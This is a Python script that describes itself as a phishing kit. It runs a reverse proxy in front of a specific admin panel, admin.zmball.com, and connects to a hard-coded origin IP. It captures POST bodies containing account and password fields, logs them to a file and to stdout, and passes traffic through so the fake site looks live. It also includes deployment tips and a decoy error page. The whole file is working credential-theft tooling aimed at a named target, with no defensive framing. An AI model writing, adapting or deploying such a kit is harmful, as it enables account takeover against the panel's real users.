#!/usr/bin/env python3
"""Phishing kit — reverse proxy for the Zambia admin panel with credential capture.

Serves the REAL admin.zmball.com panel through your domain (pixel-perfect, live JS),
intercepts POSTs containing account/password, logs them to captured/captured.log,
and forwards everything to the origin so the experience feels fully live.

Local test:   python -I proxy.py            → http://localhost:8080
Production:   put behind Caddy/nginx for TLS (see DEPLOY.md)
"""
import http.server, urllib.request, ssl, json, time, os

ORIGIN_IP = '47.87.131.191'          # Huawei Cloud origin (no Cloudflare on admin host)
ORIGIN_HOST = 'admin.zmball.com'     # SNI/Host sent to origin
# Render/Heroku-style PaaS assigns the port via $PORT; local default stays 8080
LISTEN = ('0.0.0.0', int(os.environ.get('PORT', 8080)))
CAPTURE_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'captured')
CAPTURE_LOG = os.path.join(CAPTURE_DIR, 'captured.log')

# hop-by-hop headers not worth forwarding (content-encoding is end-to-end — keep it!)
HOP = {'connection', 'keep-alive', 'transfer-encoding',
       'content-length', 'te', 'trailer', 'upgrade'}

os.makedirs(CAPTURE_DIR, exist_ok=True)
SSL_CTX = ssl._create_unverified_context()  # origin cert is *.zmball.com; we connect by IP


def capture(body, path, client_ip):
    """Log any POST body that looks like credentials.

    Dual-writes: file (local runs) + stdout (visible in Render's log stream,
    which survives container restarts on the free tier).
    """
    try:
        j = json.loads(body)
        if isinstance(j, dict) and ('account' in j or 'password' in j):
            line = (f"{time.strftime('%Y-%m-%d %H:%M:%S')} ip={client_ip} "
                    f"path={path} body={body.decode('utf-8', errors='replace')}")
            try:
                with open(CAPTURE_LOG, 'a', encoding='utf-8') as f:
                    f.write(line + '\n')
            except OSError:
                pass  # read-only fs on some PaaS — stdout still works
            print(f"CAPTURED: {line}", flush=True)
    except (ValueError, UnicodeDecodeError):
        pass


class ProxyHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'

    def _forward(self, method):
        length = int(self.headers.get('Content-Length') or 0)
        body = self.rfile.read(length) if length else b''

        if method == 'POST' and body:
            # Render/LB connects locally — use X-Forwarded-For for the real client IP
            client_ip = self.headers.get('X-Forwarded-For', self.client_address[0]).split(',')[0].strip()
            capture(body, self.path, client_ip)

        url = f'https://{ORIGIN_IP}{self.path}'
        req = urllib.request.Request(url, data=body if body else None, method=method)
        for k, v in self.headers.items():
            if k.lower() not in ('host',):
                req.add_header(k, v)
        req.add_header('Host', ORIGIN_HOST)

        try:
            with urllib.request.urlopen(req, context=SSL_CTX, timeout=25) as r:
                data = r.read()
                self.send_response(r.status)
                for k, v in r.headers.items():
                    if k.lower() not in HOP:
                        self.send_header(k, v)
                self.send_header('Content-Length', str(len(data)))
                self.end_headers()
                self.wfile.write(data)
        except Exception as e:  # origin unreachable → plausible error page
            msg = (f"<html><head><title>Service Unavailable</title></head><body>"
                   f"<h1>503 Service Temporarily Unavailable</h1>"
                   f"<p>Please try again later.</p></body></html>").encode()
            self.send_response(503)
            self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.send_header('Content-Length', str(len(msg)))
            self.end_headers()
            self.wfile.write(msg)

    def do_GET(self):
        # lightweight health endpoint for keep-warm crons (tiny response, no origin fetch)
        if self.path in ('/health', '/healthz'):
            body = b'OK'
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        self._forward('GET')

    def do_POST(self):
        self._forward('POST')

    def do_HEAD(self):
        self._forward('HEAD')

    def log_message(self, fmt, *args):  # quiet server log; captures go to file
        pass


if __name__ == '__main__':
    server = http.server.ThreadingHTTPServer(LISTEN, ProxyHandler)
    print(f"phishing proxy listening on {LISTEN[0]}:{LISTEN[1]} -> https://{ORIGIN_HOST} ({ORIGIN_IP})")
    print(f"credential capture -> {CAPTURE_LOG}")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass